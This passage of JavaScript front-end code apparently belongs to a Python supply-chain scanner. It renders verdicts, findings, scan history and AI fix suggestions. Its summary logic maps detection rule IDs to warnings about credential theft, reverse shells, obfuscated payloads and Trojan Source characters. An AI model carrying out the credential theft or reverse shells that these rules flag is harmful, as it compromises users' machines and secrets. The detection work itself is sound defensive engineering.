        techBadge.className = `badge-tag ${bannerClass === "danger" ? "badge-critical" : (bannerClass === "suspicious" ? "badge-medium" : "badge-clean")}`;
    }

    // Render NO ISOLATION warning badge if running without container isolation
    const isolationBadge = document.getElementById("isolation-mode-badge");
    if (isolationBadge) {
        if (report.isolation_label === "NO ISOLATION") {
            isolationBadge.textContent = "NO ISOLATION (Host Mode)";
            isolationBadge.className = "badge-tag badge-critical";
            isolationBadge.classList.remove("hidden");
        } else {
            isolationBadge.textContent = "Docker Container Isolated";
            isolationBadge.className = "badge-tag badge-clean";
        }
    }

    if (bannerBox) {
        bannerBox.className = `verdict-banner ${bannerClass}`;
    }
    if (bannerIcon) {
        bannerIcon.innerHTML = iconHtml;
    }

    // Big human sentence generated from real findings
    if (humanSentence) {
        humanSentence.textContent = generateHumanSummarySentence(verdict, findings);
    }

    // Scan Duration Badge
    if (durationBadge && report.execution_metrics) {
        const totalMs = (report.execution_metrics.ast_scan_ms || 0) + (report.execution_metrics.sandbox_time_ms || 0);
        durationBadge.textContent = `Duration: ${totalMs > 1000 ? (totalMs / 1000).toFixed(2) + "s" : totalMs.toFixed(1) + "ms"}`;
    }

    // 3. Concrete Action Guidance
    renderActionGuidance(verdict, findings);

    // 4. Render Findings in Simple & Technical Views
    renderFindingsViews(findings);

    // 5. Enable Export Buttons
    const btnHtml = document.getElementById("btn-export-html");
    const btnJson = document.getElementById("btn-export-json");
    if (btnHtml) btnHtml.disabled = false;
    if (btnJson) btnJson.disabled = false;

    logTerminal("SUCCESS", `[VERDICT] ${verdict} (Risk: ${riskScore}/100) — Guidance: ${plainLabel}`);
}

// ── Plain-Language Summary Generator ─────────────────────────────────────────
function generateHumanSummarySentence(verdict, findings) {
    if (!findings || findings.length === 0) {
        if (verdict === "INCONCLUSIVE") {
            return "Check could not complete safely (fail-closed). Do not install until reviewed.";
        }
        return "Looks safe. We found nothing suspicious in the code structure or runtime behavior.";
    }

    const hasCanary = findings.some(f => (f.rule_id || "").includes("CANARY") || (f.category || "").includes("CANARY"));
    const hasNet = findings.some(f => (f.rule_id || "").includes("NET") || (f.category || "").includes("SINK"));
    const hasReverse = findings.some(f => (f.rule_id || "").includes("REV"));
    const hasObf = findings.some(f => (f.rule_id || "").includes("OBF") || (f.rule_id || "").includes("B64"));
    const hasProc = findings.some(f => (f.rule_id || "").includes("PROC"));
    const hasBidi = findings.some(f => (f.rule_id || "").includes("BIDI"));

    if (hasCanary && hasNet) {
        return "Do not install this. It attempts to steal private cloud credentials and send them over the internet.";
    }
    if (hasReverse) {
        return "Do not install this. It tries to open a hidden reverse shell giving attackers remote access to your computer.";
    }
    if (hasCanary) {
        return "Do not install this. It attempts to read decoy credentials and secret system files.";
    }
    if (hasObf && hasProc) {
        return "Do not install this. It unpacks hidden disguised code and runs background shell commands.";
    }
    if (hasBidi) {
        return "Dangerous package. It uses invisible Trojan Source Unicode characters to hide malicious behavior.";
    }
    if (verdict === "CRITICAL_MALICIOUS") {
        return "Do not install this. It attempts dangerous system actions that threaten your environment.";
    }
    if (verdict === "INCONCLUSIVE") {
        return "Check could not complete safely (fail-closed). Review findings below before installing.";
    }
    if (verdict === "SUSPICIOUS") {
        return "Needs a human review. This package uses sensitive operations that may or may not be intentional.";
    }

    return "Looks safe. No critical security threats were observed during compilation or detonation.";
}

// ── Concrete Action Guidance Generator ───────────────────────────────────────
function renderActionGuidance(verdict, findings) {
    const list = document.getElementById("action-steps-list");
    if (!list) return;

    list.innerHTML = "";

    let steps = [];
    if (verdict === "CLEAN") {
        steps = [
            "This dependency passed AST structural checks and sandbox detonation with no threats detected.",
            "You can safely install this package in your development environment.",
            "Best practice: Verify the author and download count on the official PyPI registry."
        ];
    } else if (verdict === "INCONCLUSIVE") {
        steps = [
            "Do not install automatically — the safety check could not complete cleanly.",
            "Check the warning details below (for example, missing Docker sandbox or a timeout).",
            "Re-run inside Docker isolation or ask a developer to inspect the file before using it."
        ];
    } else if (verdict === "SUSPICIOUS") {
        steps = [
            "Do not install automatically in production or CI/CD pipelines.",
            "Review the flagged code lines below with your team lead or security engineer.",
            "If the sensitive operations (e.g., subprocess or decompression) are expected for this package, you may pin this exact hash."
        ];
    } else {
        steps = [
            "Do not install or execute this package under any circumstances.",
            "If this code was already run on any developer machine, immediately revoke and rotate all AWS tokens, SSH keys, and passwords.",
            "Report this package name and repository link to the Python Packaging Authority (PyPI) security response team."
        ];
    }

    steps.forEach(stepText => {
        const li = document.createElement("li");
        li.textContent = stepText;
        list.appendChild(li);
    });
}

// ── Segmented Severity Filter & Detail Sheet ─────────────────────────────────
function setSeverityFilter(level) {
    appState.severityFilter = level || "ALL";
    document.querySelectorAll("#severity-filter-control .segment-btn").forEach(btn => {
        const match = btn.getAttribute("data-severity") === appState.severityFilter;
        btn.classList.toggle("active", match);
        btn.setAttribute("aria-checked", match ? "true" : "false");
    });
    renderFindingsViews(window._allFindings || [], true);
}

function filterFindingsBySeverity(findings, filterLevel) {
    if (!filterLevel || filterLevel === "ALL") return findings;
    return findings.filter(f => {
        const sev = (f.severity || "MEDIUM").toUpperCase();
        if (filterLevel === "CRITICAL") return sev === "CRITICAL";
        if (filterLevel === "WARNING") return sev === "HIGH" || sev === "MEDIUM";
        if (filterLevel === "LOW") return sev === "LOW" || sev === "INFO";
        return true;
    });
}

function openFindingDetailSheet(findingIndex) {
    const f = (window._lastRenderedFindings || [])[findingIndex];
    const content = document.getElementById("modal-report-content");
    if (!f || !content) return;

    const ruleId = f.rule_id || f.category || "RULE-UNKNOWN";
    const explanation = getRuleExplanation(ruleId, f.description || f.message, f.snippet || f.evidence);
    const severity = (f.severity || "MEDIUM").toUpperCase();
    const mitre = f.mitre_tag || f.mitre_id || "T1059";

    let badgeClass = "badge-medium";
    if (severity === "CRITICAL") badgeClass = "badge-critical";
    else if (severity === "LOW") badgeClass = "badge-low";

    content.innerHTML = `
        <div style="display: flex; flex-direction: column; gap: var(--space-4);">
            <div style="display: flex; justify-content: space-between; align-items: center; gap: 8px; flex-wrap: wrap;">
                <span class="badge-tag ${badgeClass}">${escapeHtml(severity)}</span>
                <a href="https://attack.mitre.org/techniques/${escapeHtml(mitre.replace('.', '/'))}" target="_blank" rel="noopener" class="mitre-tag">
                    <i class="fa-solid fa-arrow-up-right-from-square" aria-hidden="true"></i> ${escapeHtml(mitre)}
                </a>
            </div>
            <div>
                <h4 style="margin-bottom: 4px;">${escapeHtml(explanation.title)}</h4>
                <p class="text-secondary" style="font-size: 0.92rem;"><strong>Why this is risky:</strong> ${escapeHtml(explanation.risk)}</p>
            </div>
            <div>
                <p class="text-secondary" style="font-size: 0.92rem;"><strong>What we observed:</strong> ${escapeHtml(f.description || f.message || explanation.whatSaw)}</p>
            </div>
            ${f.ai_explanation ? `<div class="finding-ai-note"><strong>AI explanation:</strong> ${escapeHtml(f.ai_explanation)}</div>` : ""}
            <div>
                <div style="font-size: 0.82rem; font-weight: 600; color: var(--text-secondary); margin-bottom: 4px;">
                    Code Snippet ${f.line !== undefined ? `(Line ${escapeHtml(f.line)})` : ""}
                </div>
                <pre class="code-snippet-block"><code>${escapeHtml(f.snippet || f.evidence || "# No source snippet captured for this event.")}</code></pre>
            </div>
            <div style="display: flex; justify-content: space-between; align-items: center; gap: var(--space-2); border-top: 1px solid var(--border-subtle); padding-top: var(--space-3); flex-wrap: wrap;">
                <span class="text-muted" style="font-size: 0.8rem;">Rule: <code>${escapeHtml(ruleId)}</code></span>
                <div style="display: flex; gap: var(--space-2);">
                    <button type="button" class="btn-secondary" onclick="closeModal('report-modal')">Close</button>
                    <button type="button" class="btn-primary" style="min-height: 38px; padding: 6px 16px; font-size: 0.88rem;" onclick="closeModal('report-modal'); openAiFixModal(${findingIndex});">
                        <i class="fa-solid fa-wand-magic-sparkles" aria-hidden="true"></i> Suggest Fix
                    </button>
                </div>
            </div>
        </div>
    `;
    openModal("report-modal");
}

// ── Render Findings (Simple Cards & Technical Table) ─────────────────────────
function renderFindingsViews(rawFindings, isFiltered = false) {
    if (!isFiltered) {
        window._allFindings = Array.isArray(rawFindings) ? rawFindings : [];
    }
    const allFindings = window._allFindings || [];
    const findings = filterFindingsBySeverity(allFindings, appState.severityFilter);

    const countPill = document.getElementById("findings-count-pill");
    if (countPill) {
        if (appState.severityFilter !== "ALL" && allFindings.length !== findings.length) {
            countPill.textContent = `${findings.length} of ${allFindings.length} finding${allFindings.length === 1 ? "" : "s"}`;
        } else {
            countPill.textContent = `${findings.length} finding${findings.length === 1 ? "" : "s"}`;
        }
    }

    const simpleCards = document.getElementById("simple-cards-container");
    const techTbody = document.getElementById("technical-findings-tbody");

    // Empty state (Friendly inline SVG, zero external images)
    if (!findings || findings.length === 0) {
        const isFilteredEmpty = allFindings.length > 0 && appState.severityFilter !== "ALL";
        const emptyMessage = isFilteredEmpty
            ? "No findings match this severity filter. Select All to inspect every alert."
            : "<strong>No known indicators found.</strong> Nothing suspicious was spotted in code checks or sandbox detonation (not a guarantee).";

        if (simpleCards) {
            simpleCards.innerHTML = `
                <div class="empty-state">
                    <svg class="empty-svg" viewBox="0 0 64 64" fill="none" aria-hidden="true">
                        <path d="M32 8L12 16v14c0 13.5 8.5 23.2 20 26 11.5-2.8 20-12.5 20-26V16L32 8z" stroke="currentColor" stroke-width="2.5" opacity="0.4"/>
                        <path d="M23 32l6 6 12-13" stroke="var(--status-safe)" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"/>
                    </svg>
                    <p>${emptyMessage}</p>
                </div>
            `;
        }
        if (techTbody) {
            techTbody.innerHTML = `
                <tr>
                    <td colspan="6" style="text-align: center; padding: var(--space-6);">
                        <div class="empty-state" style="padding: var(--space-3);">
                            <svg class="empty-svg" style="width: 44px; height: 44px;" viewBox="0 0 64 64" fill="none" aria-hidden="true">
                                <path d="M32 8L12 16v14c0 13.5 8.5 23.2 20 26 11.5-2.8 20-12.5 20-26V16L32 8z" stroke="currentColor" stroke-width="2.5" opacity="0.4"/>
                                <path d="M23 32l6 6 12-13" stroke="var(--status-safe)" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"/>
                            </svg>
                            <p>${isFilteredEmpty ? "No matching findings for current filter." : "No findings recorded in AST or sandbox checks."}</p>
                        </div>
                    </td>
                </tr>
            `;
        }
        window._lastRenderedFindings = [];
        return;
    }

    // 1. Simple View (Top 3 findings with plain English cards)
    if (simpleCards) {
        simpleCards.innerHTML = "";
        const topFindings = findings.slice(0, 3);

        topFindings.forEach((f, idx) => {
            const ruleId = f.rule_id || f.category || "RULE-UNKNOWN";
            const explanation = getRuleExplanation(ruleId, f.description, f.snippet || f.evidence);
            const severity = (f.severity || "MEDIUM").toUpperCase();

            const card = document.createElement("div");
            card.className = "finding-card";
            card.setAttribute("role", "button");
            card.setAttribute("tabindex", "0");
            card.setAttribute("onclick", `openFindingDetailSheet(${idx})`);
            card.setAttribute("onkeydown", `if(event.key==='Enter'||event.key===' '){event.preventDefault();openFindingDetailSheet(${idx});}`);

            let badgeClass = "badge-medium";
            if (severity === "CRITICAL") badgeClass = "badge-critical";
            else if (severity === "HIGH") badgeClass = "badge-high";
            else if (severity === "LOW") badgeClass = "badge-low";

            const aiNoteHtml = f.ai_explanation
                ? `<div class="finding-ai-note"><strong>AI explanation:</strong> ${escapeHtml(f.ai_explanation)}</div>`
                : "";
            card.innerHTML = `
                <div class="finding-header">
                    <span class="finding-plain-title"><i class="fa-solid fa-triangle-exclamation" aria-hidden="true"></i> ${escapeHtml(explanation.title)}</span>
                    <span class="badge-tag ${badgeClass}">${escapeHtml(severity)}</span>
                </div>
                <div class="finding-reason-text"><strong>Why this is risky:</strong> ${escapeHtml(explanation.risk)}</div>
                <div class="finding-saw-text"><strong>What we saw:</strong> ${escapeHtml(explanation.whatSaw)}</div>
                ${aiNoteHtml}
                <div class="finding-meta-row">
                    <span class="rule-id-secondary">Rule: ${escapeHtml(ruleId)}</span>
                    <span>${f.line ? `Line ${escapeHtml(f.line)} &bull; ` : ""}Tap for details &rarr;</span>
                </div>
            `;
            simpleCards.appendChild(card);
        });

        if (findings.length > 3) {
            const moreNote = document.createElement("p");
            moreNote.className = "text-muted";
            moreNote.style.fontSize = "0.86rem";
            moreNote.style.textAlign = "center";
            moreNote.style.marginTop = "var(--space-2)";
            moreNote.innerHTML = `+ ${findings.length - 3} more finding(s). Switch to <strong>Technical</strong> above to inspect every row.`;
            simpleCards.appendChild(moreNote);
        }
    }

    // 2. Technical View Table
    if (techTbody) {
        techTbody.innerHTML = "";

        findings.forEach((f, idx) => {
            const ruleId = f.rule_id || f.category || "RULE-UNKNOWN";
            const severity = (f.severity || "MEDIUM").toUpperCase();
            const desc = f.description || f.message || "Security finding triggered";
            const line = f.line !== undefined ? f.line : "--";
            const mitre = f.mitre_id || f.mitre_tag || "T1059";

            let badgeClass = "badge-medium";
            if (severity === "CRITICAL") badgeClass = "badge-critical";
            else if (severity === "HIGH") badgeClass = "badge-high";
            else if (severity === "LOW") badgeClass = "badge-low";

            const tr = document.createElement("tr");
            tr.innerHTML = `
                <td><span class="badge-tag ${badgeClass}">${escapeHtml(severity)}</span></td>
                <td><code>${escapeHtml(ruleId)}</code></td>
                <td>
                    <div>${escapeHtml(desc)}</div>
                    ${f.ai_explanation ? `<div class="finding-ai-note"><strong>AI explanation:</strong> ${escapeHtml(f.ai_explanation)}</div>` : ""}
                    ${f.snippet ? `<pre class="code-snippet-pre">${escapeHtml(f.snippet)}</pre>` : ""}
                </td>
                <td>${escapeHtml(line)}</td>
                <td>
                    <a href="https://attack.mitre.org/techniques/${escapeHtml(mitre.replace('.', '/'))}" target="_blank" rel="noopener" class="mitre-tag" title="View MITRE technique definition">
                        <i class="fa-solid fa-arrow-up-right-from-square" aria-hidden="true"></i> ${escapeHtml(mitre)}
                    </a>
                </td>
                <td>
                    <div style="display: flex; gap: 6px; flex-wrap: wrap;">
                        <button type="button" class="btn-secondary" style="font-size: 0.76rem; min-height: 32px; padding: 4px 10px;" onclick="openFindingDetailSheet(${idx})" title="Open detailed snippet sheet">
                            Inspect
                        </button>
                        <button type="button" class="btn-secondary" style="font-size: 0.76rem; min-height: 32px; padding: 4px 10px;" onclick="openAiFixModal(${idx})" title="Suggest automated fix">
                            <i class="fa-solid fa-wand-magic-sparkles" aria-hidden="true"></i> Fix
                        </button>
                    </div>
                </td>
            `;
            techTbody.appendChild(tr);
        });
    }

    // Cache filtered findings for detail sheet & AI Fix modal
    window._lastRenderedFindings = findings;
}

// ── Report Export Handlers ───────────────────────────────────────────────────
function exportReport(format) {
    if (!appState.currentScanReport) {
        alert("Please run a scan first before exporting.");
        return;
    }

    const scanId = appState.currentScanReport.scan_id || appState.currentScanReport.id;

    if (format === "html") {
        if (scanId) {
            window.open(`${API_BASE_URL}/api/scan/${scanId}/report/html`, "_blank");
        } else {
            alert("No persistent scan ID available for this scan session.");
        }
    } else if (format === "json") {
        const jsonStr = JSON.stringify(appState.currentScanReport, null, 2);
        const blob = new Blob([jsonStr], { type: "application/json" });
        const url = URL.createObjectURL(blob);
        const a = document.createElement("a");
        a.href = url;
        a.download = `supplyshield_report_${scanId || Date.now()}.json`;
        document.body.appendChild(a);
        a.click();
        document.body.removeChild(a);
        URL.revokeObjectURL(url);
    }
}

function copyCliCommand() {
    const cliText = `python -m supplyshield scan input_sample.py --timeout 10 --strict`;
    navigator.clipboard.writeText(cliText)
        .then(() => alert(`CLI scan command copied to clipboard:\n${cliText}`))
        .catch(() => alert("Could not copy CLI command."));
}

// ── Scan Audit History Loader & Filter ───────────────────────────────────────
async function loadHistoryData() {
    const tbody = document.getElementById("history-table-tbody");
    if (!tbody) return;

    tbody.innerHTML = `<tr><td colspan="6" class="text-muted" style="text-align: center; padding: var(--space-4);">Loading historical records from SQLite ledger...</td></tr>`;

    try {
        const res = await fetch(`${API_BASE_URL}/api/history`, {
            headers: getAuthHeaders()
        });

        if (!res.ok) throw new Error(`HTTP ${res.status}`);

        const data = await res.json();
        appState.historyData = Array.isArray(data) ? data : (data.scans || []);
        renderHistoryTable(appState.historyData);

    } catch (err) {
        tbody.innerHTML = `
            <tr>
                <td colspan="6" style="text-align: center; color: var(--color-critical); padding: var(--space-4);">
                    <i class="fa-solid fa-circle-exclamation" aria-hidden="true"></i> Failed to load audit history: ${escapeHtml(err.message)}
                </td>
            </tr>
        `;
    }
}

function setHistoryVerdictFilter(verdict) {
    appState.historyVerdictFilter = verdict || "ALL";
    const hiddenInput = document.getElementById("history-verdict-filter");
    if (hiddenInput) hiddenInput.value = appState.historyVerdictFilter;
    document.querySelectorAll("#history-filter-control .segment-btn").forEach(btn => {
        const match = btn.getAttribute("data-verdict") === appState.historyVerdictFilter;
        btn.classList.toggle("active", match);
        btn.setAttribute("aria-checked", match ? "true" : "false");
    });
    filterHistoryTable();
}

function filterHistoryTable() {
    const searchVal = (document.getElementById("history-search-input")?.value || "").toLowerCase().trim();
    const verdictFilter = appState.historyVerdictFilter || document.getElementById("history-verdict-filter")?.value || "ALL";

    const filtered = appState.historyData.filter(item => {
        const pkgName = item.package_name || item.target_file || "";
        const matchesSearch = !searchVal || 
            String(item.id).toLowerCase().includes(searchVal) ||
            String(pkgName).toLowerCase().includes(searchVal);

        let matchesVerdict = verdictFilter === "ALL" || item.verdict === verdictFilter;
        if (verdictFilter === "SUSPICIOUS" && item.verdict === "INCONCLUSIVE") {
            matchesVerdict = true;
        }

        return matchesSearch && matchesVerdict;
    });

    renderHistoryTable(filtered);
}

function renderHistoryTable(records) {
    const tbody = document.getElementById("history-table-tbody");
    if (!tbody) return;

    if (!records || records.length === 0) {
        tbody.innerHTML = `
            <tr>
                <td colspan="6" style="text-align: center; padding: var(--space-6);">
                    <div class="empty-state">
                        <svg class="empty-svg" viewBox="0 0 64 64" fill="none" aria-hidden="true">
                            <circle cx="32" cy="32" r="22" stroke="currentColor" stroke-width="2.5" opacity="0.35"/>
                            <path d="M32 20v13l8 5" stroke="currentColor" stroke-width="2.8" stroke-linecap="round" stroke-linejoin="round"/>
                        </svg>
                        <p>No scan records found matching your filter.</p>
                        <button type="button" class="btn-primary" onclick="navigateTo('scan')" style="margin-top: 4px;">Run a safety check</button>
                    </div>
                </td>
            </tr>
        `;
        return;
    }

    tbody.innerHTML = "";

    records.forEach(item => {
        const idSafe = escapeHtml(item.id);
        const targetSafe = escapeHtml(item.package_name || item.target_file || "snippet.py");
        const riskVal = Math.round(item.composite_risk_score !== undefined ? item.composite_risk_score : (item.risk_score || 0));
        const verdictSafe = escapeHtml(item.verdict || "CLEAN");
        const slsaSafe = escapeHtml(item.slsa_level || item.slsa_tier || "SLSA-inspired heuristic");
        const rawTime = item.scan_timestamp || item.created_at;
        const dateSafe = rawTime ? String(rawTime) : "--";

        let badgeClass = "badge-clean";
        if (item.verdict === "CRITICAL_MALICIOUS") badgeClass = "badge-critical";
        else if (item.verdict === "SUSPICIOUS" || item.verdict === "INCONCLUSIVE") badgeClass = "badge-medium";

        const tr = document.createElement("tr");
        tr.innerHTML = `
            <td><strong>#${idSafe}</strong><br><span class="text-muted" style="font-size: 0.72rem;">${escapeHtml(dateSafe)}</span></td>
            <td><code>${targetSafe}</code></td>
            <td><strong>${riskVal}</strong>/100</td>
            <td><span class="badge-tag ${badgeClass}">${verdictSafe}</span></td>
            <td><span class="badge-tag badge-slsa">${slsaSafe}</span></td>
            <td>
                <button type="button" class="btn-secondary" style="font-size: 0.75rem; padding: 4px 8px;" onclick="viewScanDetails(${item.id})">
                    <i class="fa-solid fa-eye" aria-hidden="true"></i> View
                </button>
            </td>
        `;
        tbody.appendChild(tr);
    });
}

async function viewScanDetails(scanId) {
    try {
        const res = await fetch(`${API_BASE_URL}/api/scan/${scanId}`, {
            headers: getAuthHeaders()
        });
        if (!res.ok) throw new Error(`HTTP ${res.status}`);

        const data = await res.json();
        const scanObj = data.report || data;
        const combinedFindings = scanObj.findings || [
            ...(scanObj.static_findings || []),
            ...(scanObj.dynamic_findings || [])
        ];

        const content = document.getElementById("modal-report-content");
        if (content) {
            content.innerHTML = `
                <div style="font-family: var(--font-mono); line-height: 1.6;">
                    <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 16px;">
                        <div>
                            <p style="margin:0;"><strong>Audit ID:</strong> #${escapeHtml(scanId)}</p>
                            <p style="margin:0;"><strong>Target Package:</strong> <code>${escapeHtml(scanObj.package_name || scanObj.target_file || "snippet.py")}</code></p>
                        </div>
                        <div style="display: flex; gap: 8px;">
                            <button type="button" class="btn-primary" style="padding: 6px 12px; font-size: 12px;" onclick="window.open('${API_BASE_URL}/api/scan/${scanId}/report/html', '_blank')">
                                <i class="fa-solid fa-file-code" aria-hidden="true"></i> HTML Report
                            </button>
                        </div>
                    </div>
                    <p><strong>Verdict:</strong> ${escapeHtml(scanObj.verdict || "UNKNOWN")}</p>
                    <p><strong>Risk Score:</strong> <span style="font-size: 18px; font-weight: 700;">${Math.round(scanObj.risk_score || scanObj.composite_risk_score || 0)}/100</span></p>
                    <p><strong>Timestamp:</strong> ${escapeHtml(scanObj.scan_timestamp || scanObj.created_at || new Date().toISOString())}</p>
                    <hr style="border: 0; border-top: 1px solid var(--border-subtle); margin: 14px 0;">
                    <h5>Findings Payload (${combinedFindings.length}):</h5>
                    <pre style="background: var(--bg-app); border: 1px solid var(--border-subtle); padding: 12px; border-radius: var(--radius-md); font-size: 11px; max-height: 240px; overflow-y: auto;">${escapeHtml(JSON.stringify(combinedFindings, null, 2))}</pre>
                </div>
            `;
        }

        openModal("report-modal");

    } catch (err) {
        alert(`Could not load scan details: ${err.message}`);
    }
}

// ── Automated AI Security Remediation Modal ──────────────────────────────────
async function openAiFixModal(findingIndex) {
    const finding = (window._lastRenderedFindings || [])[findingIndex];
    if (!finding) return;

    const modalBody = document.getElementById("ai-fix-modal-body");
    openModal("ai-fix-modal");

    if (modalBody) {
        modalBody.innerHTML = `
            <div style="text-align: center; padding: var(--space-6);">
                <i class="fa-solid fa-circle-notch fa-spin" style="font-size: 2rem; color: var(--color-accent);" aria-hidden="true"></i>
                <p style="margin-top: var(--space-3); font-weight: 600;">Generating automated security patch &amp; refactoring code...</p>
            </div>
        `;
    }

    try {
        const payload = {
            code_snippet: finding.snippet || document.getElementById("code-input")?.value || "",
            rule_id: finding.rule_id || finding.category || "SECURITY_VULNERABILITY",
            description: finding.description || "Security Finding Detected",
            language: "python"
        };

        const res = await fetch(`${API_BASE_URL}/api/scan/ai-fix`, {
            method: "POST",
            headers: {
                "Content-Type": "application/json",
                ...getAuthHeaders()
            },
            body: JSON.stringify(payload)
        });

        if (!res.ok) throw new Error(`HTTP ${res.status}`);

        const data = await res.json();

        if (modalBody) {
            modalBody.innerHTML = `
                <div style="display: flex; flex-direction: column; gap: var(--space-3);">
                    <div style="display: flex; justify-content: space-between; align-items: center;">
                        <span style="font-weight: 700; font-size: 1rem; color: var(--color-accent);"><i class="fa-solid fa-shield-halved" aria-hidden="true"></i> ${escapeHtml(data.title || "Automated Remediation")}</span>
                        <span class="badge-tag badge-slsa">${escapeHtml(data.provider || "Local Deterministic Engine")}</span>
                    </div>

                    <div style="background: var(--bg-surface-elevated); border-left: 3px solid var(--color-accent); padding: var(--space-3); border-radius: var(--radius-sm); font-size: 0.84rem;">
                        <strong>Security Analysis:</strong> ${escapeHtml(data.explanation || "No explanation provided.")}
                    </div>

                    <div>
                        <h5 style="margin-bottom: 4px; color: var(--color-critical); font-size: 0.84rem;"><i class="fa-solid fa-bug" aria-hidden="true"></i> Vulnerable Pattern:</h5>
                        <pre style="background: var(--color-critical-bg); border: 1px solid var(--color-critical-border); padding: var(--space-2); border-radius: var(--radius-sm); font-family: var(--font-mono); font-size: 0.78rem; overflow-x: auto;">${escapeHtml(data.original_code || "")}</pre>
                    </div>

                    <div>
                        <h5 style="margin-bottom: 4px; color: var(--color-clean); font-size: 0.84rem;"><i class="fa-solid fa-circle-check" aria-hidden="true"></i> Secure Replacement (Patch):</h5>
                        <pre style="background: var(--color-clean-bg); border: 1px solid var(--color-clean-border); padding: var(--space-2); border-radius: var(--radius-sm); font-family: var(--font-mono); font-size: 0.78rem; overflow-x: auto;">${escapeHtml(data.fixed_code || "")}</pre>
                    </div>

                    <div style="display: flex; justify-content: flex-end; gap: var(--space-2); margin-top: var(--space-2);">
                        <button type="button" class="btn-secondary" onclick="navigator.clipboard.writeText(\`${escapeJs(data.fixed_code || "")}\`); alert('Copied patch to clipboard!');">
                            <i class="fa-solid fa-copy" aria-hidden="true"></i> Copy Patch
                        </button>
                        <button type="button" class="btn-primary" onclick="closeModal('ai-fix-modal')">Done</button>
                    </div>
                </div>
            `;
        }
    } catch (err) {
        if (modalBody) {
            modalBody.innerHTML = `
                <div style="text-align: center; padding: var(--space-4); color: var(--color-critical);">
                    <i class="fa-solid fa-triangle-exclamation" style="font-size: 2rem;" aria-hidden="true"></i>
                    <p style="margin-top: 8px;">Remediation failed: ${escapeHtml(err.message)}</p>
                </div>
            `;
        }
    }
}

// ── Onboarding Tour Controller ───────────────────────────────────────────────
function checkFirstRunTour() {
    const seen = sessionStorage.getItem("supplyshield_tour_seen");
    if (!seen) {
        startTour();
    }
}

function startTour() {
    appState.tourCurrentStep = 0;
    renderTourStep();
    openModal("tour-modal");
}

function renderTourStep() {
    const container = document.getElementById("tour-step-content");
    if (!container) return;

    const step = TOUR_STEPS[appState.tourCurrentStep];
    const isLast = appState.tourCurrentStep === TOUR_STEPS.length - 1;

    container.innerHTML = `
        <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: var(--space-3);">
            <h4 style="margin: 0; font-size: 1.05rem;">${step.title}</h4>
            <span class="badge-tag badge-slsa">${step.badge}</span>
        </div>
        <p class="text-secondary" style="font-size: 0.88rem; line-height: 1.6; margin-bottom: var(--space-6);">
            ${step.body}
        </p>
        <div style="display: flex; justify-content: space-between; align-items: center;">
            <button type="button" class="btn-secondary" onclick="skipTour()">Skip tour</button>
            <div style="display: flex; gap: var(--space-2);">
                ${appState.tourCurrentStep > 0 ? `<button type="button" class="btn-secondary" onclick="prevTourStep()">Back</button>` : ""}
                <button type="button" class="btn-primary" onclick="${isLast ? "finishTour()" : "nextTourStep()"}">
                    ${isLast ? "Finish &amp; Start" : "Next"}
                </button>
            </div>
        </div>
    `;
}

function nextTourStep() {
    if (appState.tourCurrentStep < TOUR_STEPS.length - 1) {
        appState.tourCurrentStep++;
        renderTourStep();
    }
}

function prevTourStep() {
    if (appState.tourCurrentStep > 0) {
        appState.tourCurrentStep--;
        renderTourStep();
    }
}

function skipTour() {
    sessionStorage.setItem("supplyshield_tour_seen", "true");
    closeModal("tour-modal");
}

function finishTour() {
    sessionStorage.setItem("supplyshield_tour_seen", "true");
    closeModal("tour-modal");
}

// ── Glossary Initializer (About Page & Tooltips) ─────────────────────────────
function initGlossary() {
    const grid = document.getElementById("glossary-items-grid");
    if (!grid) return;

    grid.innerHTML = "";

    Object.keys(GLOSSARY).forEach(key => {
        const item = GLOSSARY[key];
        const card = document.createElement("div");
        card.style.background = "var(--bg-surface-elevated)";
        card.style.border = "1px solid var(--border-subtle)";
        card.style.borderRadius = "var(--radius-md)";
        card.style.padding = "var(--space-3)";

        card.innerHTML = `
            <div style="font-weight: 700; color: var(--color-accent); font-size: 0.88rem; margin-bottom: 4px;">
                <i class="fa-solid fa-circle-question" aria-hidden="true"></i> ${escapeHtml(item.term)}
            </div>
            <p style="font-size: 0.80rem; color: var(--text-secondary); margin: 0; line-height: 1.5;">
                ${escapeHtml(item.explanation)}
            </p>
        `;
        grid.appendChild(card);
    });
}

// ── API Key Settings Manager ─────────────────────────────────────────────────
function saveApiKey() {
    const input = document.getElementById("api-key-input");
    const keyVal = input ? input.value.trim() : "";
    if (keyVal) {
        sessionStorage.setItem("supplyshield_api_key", keyVal);
        alert("API Key saved in sessionStorage (will expire when this browser tab closes).");
    } else {
        sessionStorage.removeItem("supplyshield_api_key");
        alert("API Key cleared.");
    }
    closeModal("settings-modal");
    checkBackendHealth();
}

// ── Generic Modal Helpers ────────────────────────────────────────────────────
function openModal(modalId) {
    const modal = document.getElementById(modalId);
    if (modal) {
        modal.classList.remove("hidden");
        // Focus first focusable element for accessibility
        const focusable = modal.querySelector("button, input, select, textarea");
        if (focusable) focusable.focus();
    }
}

function closeModal(modalId) {
    const modal = document.getElementById(modalId);
    if (modal) {
        modal.classList.add("hidden");
    }
}

// Close modals on Escape key
document.addEventListener("keydown", (e) => {
    if (e.key === "Escape") {
        document.querySelectorAll(".modal-overlay:not(.hidden)").forEach(m => {
            m.classList.add("hidden");
        });
    }
});

// ── HTML / JS Sanitization Helpers ───────────────────────────────────────────
function escapeHtml(str) {
    if (str === null || str === undefined) return "";
    return String(str)
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;")
        .replace(/'/g, "&#39;");
}

function escapeJs(str) {
    if (!str) return "";
    return String(str)
        .replace(/\\/g, "\\\\")
        .replace(/`/g, "\\`")
        .replace(/\$/g, "\\$");
}

// Global window exposure for HTML event handlers
window.navigateTo = navigateTo;
window.setViewMode = setViewMode;
window.switchInputTab = switchInputTab;
window.loadPresetSample = loadPresetSample;
window.loadPresetFromDropdown = loadPresetFromDropdown;
window.updateCharCount = updateCharCount;
window.executeScan = executeScan;
window.exportReport = exportReport;
window.copyCliCommand = copyCliCommand;
window.loadHistoryData = loadHistoryData;
window.filterHistoryTable = filterHistoryTable;
window.setHistoryVerdictFilter = setHistoryVerdictFilter;
window.setSeverityFilter = setSeverityFilter;
window.openFindingDetailSheet = openFindingDetailSheet;
window.showScanError = showScanError;
window.hideScanError = hideScanError;
window.viewScanDetails = viewScanDetails;
window.openAiFixModal = openAiFixModal;
